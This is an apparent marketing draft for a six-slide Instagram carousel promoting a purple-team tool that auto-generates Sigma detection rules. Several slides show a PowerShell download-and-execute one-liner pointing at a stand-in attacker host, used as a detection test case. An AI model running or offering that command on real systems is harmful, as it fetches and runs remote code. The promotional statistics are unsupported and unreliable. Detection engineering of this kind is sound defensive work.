# Instagram Carousel 5: "Detection Rules: From Theory to Your Environment" (6 slides)
**Hook:** WHY_DO_PEOPLE + HOW_TO_GET_RESULT
**Dimensions:** 1080×1080 per slide

---

## Slide 1: Cover
```
┌─────────────────────────────────────────────────────────────┐
│  WHY DO PEOPLE WRITE SIGMA RULES                            │
│  AGAINST ATT&CK DEFINITIONS?                                │
│                                                             │
│  ATT&CK: "PowerShell" → Rule: `powershell.exe -enc`        │
│  Reality: `pwsh -c "IEX (iwr evil.com)"` → **Rule MISSES** │
│                                                             │
│  Swipe for the fix →                                       │
└─────────────────────────────────────────────────────────────┘
```

---

## Slide 2: The Gap
```
┌─────────────────────────────────────────────────────────────┐
│  THE GAP: 77% OF RULES MISS ACTUAL TTP EXECUTION           │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  WRITTEN FOR THEORY                                │   │
│  │  NOT FOR YOUR ACTUAL COMMAND LINES                 │   │
│  │  NO TEST CASES                                     │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  ATT&CK Definition: "PowerShell"                           │
│  Your Environment: `pwsh -c "IEX (iwr evil.com)"`          │
│  Your Rule: `powershell.exe -enc`                          │
│                                                             │
│  **RESULT: Rule MISSES the attack**                        │
│                                                             │
│  Swipe →                                                   │
└─────────────────────────────────────────────────────────────┘
```

---

## Slide 3: Vorsyghta's Way
```
┌─────────────────────────────────────────────────────────────┐
│  VORSYGHTA: RED EXECUTES → BLUE ALERTS → PURPLE CORRELATES │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  1. Red executes T1566.001 with REAL commands      │   │
│  │     `pwsh -c "IEX (iwr evil.com)"`                 │   │
│  │                                                     │   │
│  │  2. Blue (your Splunk) generates REAL alerts       │   │
│  │                                                     │   │
│  │  3. Purple correlates: "Red ran X, Blue missed Y"  │   │
│  │                                                     │   │
│  │  4. Auto-generates Sigma with EXACT command        │   │
│  │     as test case                                    │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  Rules that work in YOUR environment. Not theoretical.     │
│                                                             │
│  Swipe →                                                   │
└─────────────────────────────────────────────────────────────┘
```

---

## Slide 4: Auto-Generated Sigma
```
┌─────────────────────────────────────────────────────────────┐
│  AUTO-GENERATED SIGMA WITH YOUR COMMAND AS TEST CASE        │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  title: "T1566.001 - Phishing via PowerShell"      │   │
│  │  technique_id: T1566.001                           │   │
│  │  tactic: initial_access                            │   │
│  │  test_command: pwsh -c "IEX (iwr evil.com)"       │   │
│  │  FP_estimate: <5%                                  │   │
│  │  validation: "Executed in EX-2024-001, detected"  │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  Every rule carries:                                       │
│  • technique_id + tactic                                   │
│  • test_command (YOUR actual command)                      │
│  • FP_estimate                                             │
│  • validation evidence                                     │
│                                                             │
│  Swipe →                                                   │
└─────────────────────────────────────────────────────────────┘
```

---

## Slide 5: Time Comparison
```
┌─────────────────────────────────────────────────────────────┐
│  72 HOURS → 14 MINUTES                                      │
│                                                             │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  OLD WAY (72 HOURS)                                │   │
│  │  CVE → Analyst → Rule → QA → Deploy → Document    │   │
│  └─────────────────────────────────────────────────────┘   │
│                            ↓                                │
│  ┌─────────────────────────────────────────────────────┐   │
│  │  NEW WAY (14 MINUTES)                              │   │
│  │  One exercise run                                  │   │
│  └─────────────────────────────────────────────────────┘   │
│                                                             │
│  Old: CVE → Analyst → Rule → QA → Deploy → Document       │
│  New: `vorsyghta exercise run --teams all`                 │
│                                                             │
│  Swipe →                                                   │
└─────────────────────────────────────────────────────────────┘
```

---

## Slide 6: CTA
```
┌─────────────────────────────────────────────────────────────┐
│  RULES THAT WORK IN YOUR ENVIRONMENT                        │
│ NOT THEORETICAL. MEASURED.                                  │
│                                                             │
│  `vorsyghta exercise run --teams all`                      │
│                                                             │
│  pip install vorsyghta                                      │
│  github.com/QuantumindSSI/Vorsyghta                         │
│                                                             │
│  #DetectionEngineering #Sigma #PurpleTeam #Automation #Vorsyghta │
└─────────────────────────────────────────────────────────────┘
```

---

## Carousel Settings
- **Format:** 6 slides, 1080×1080 each
- **Cover:** Slide 1
- **CTA:** Slide 6
- **Hashtags:** #DetectionEngineering #Sigma #PurpleTeam #Automation #Vorsyghta #MITRE #SIEM #SOAR #ContinuousValidation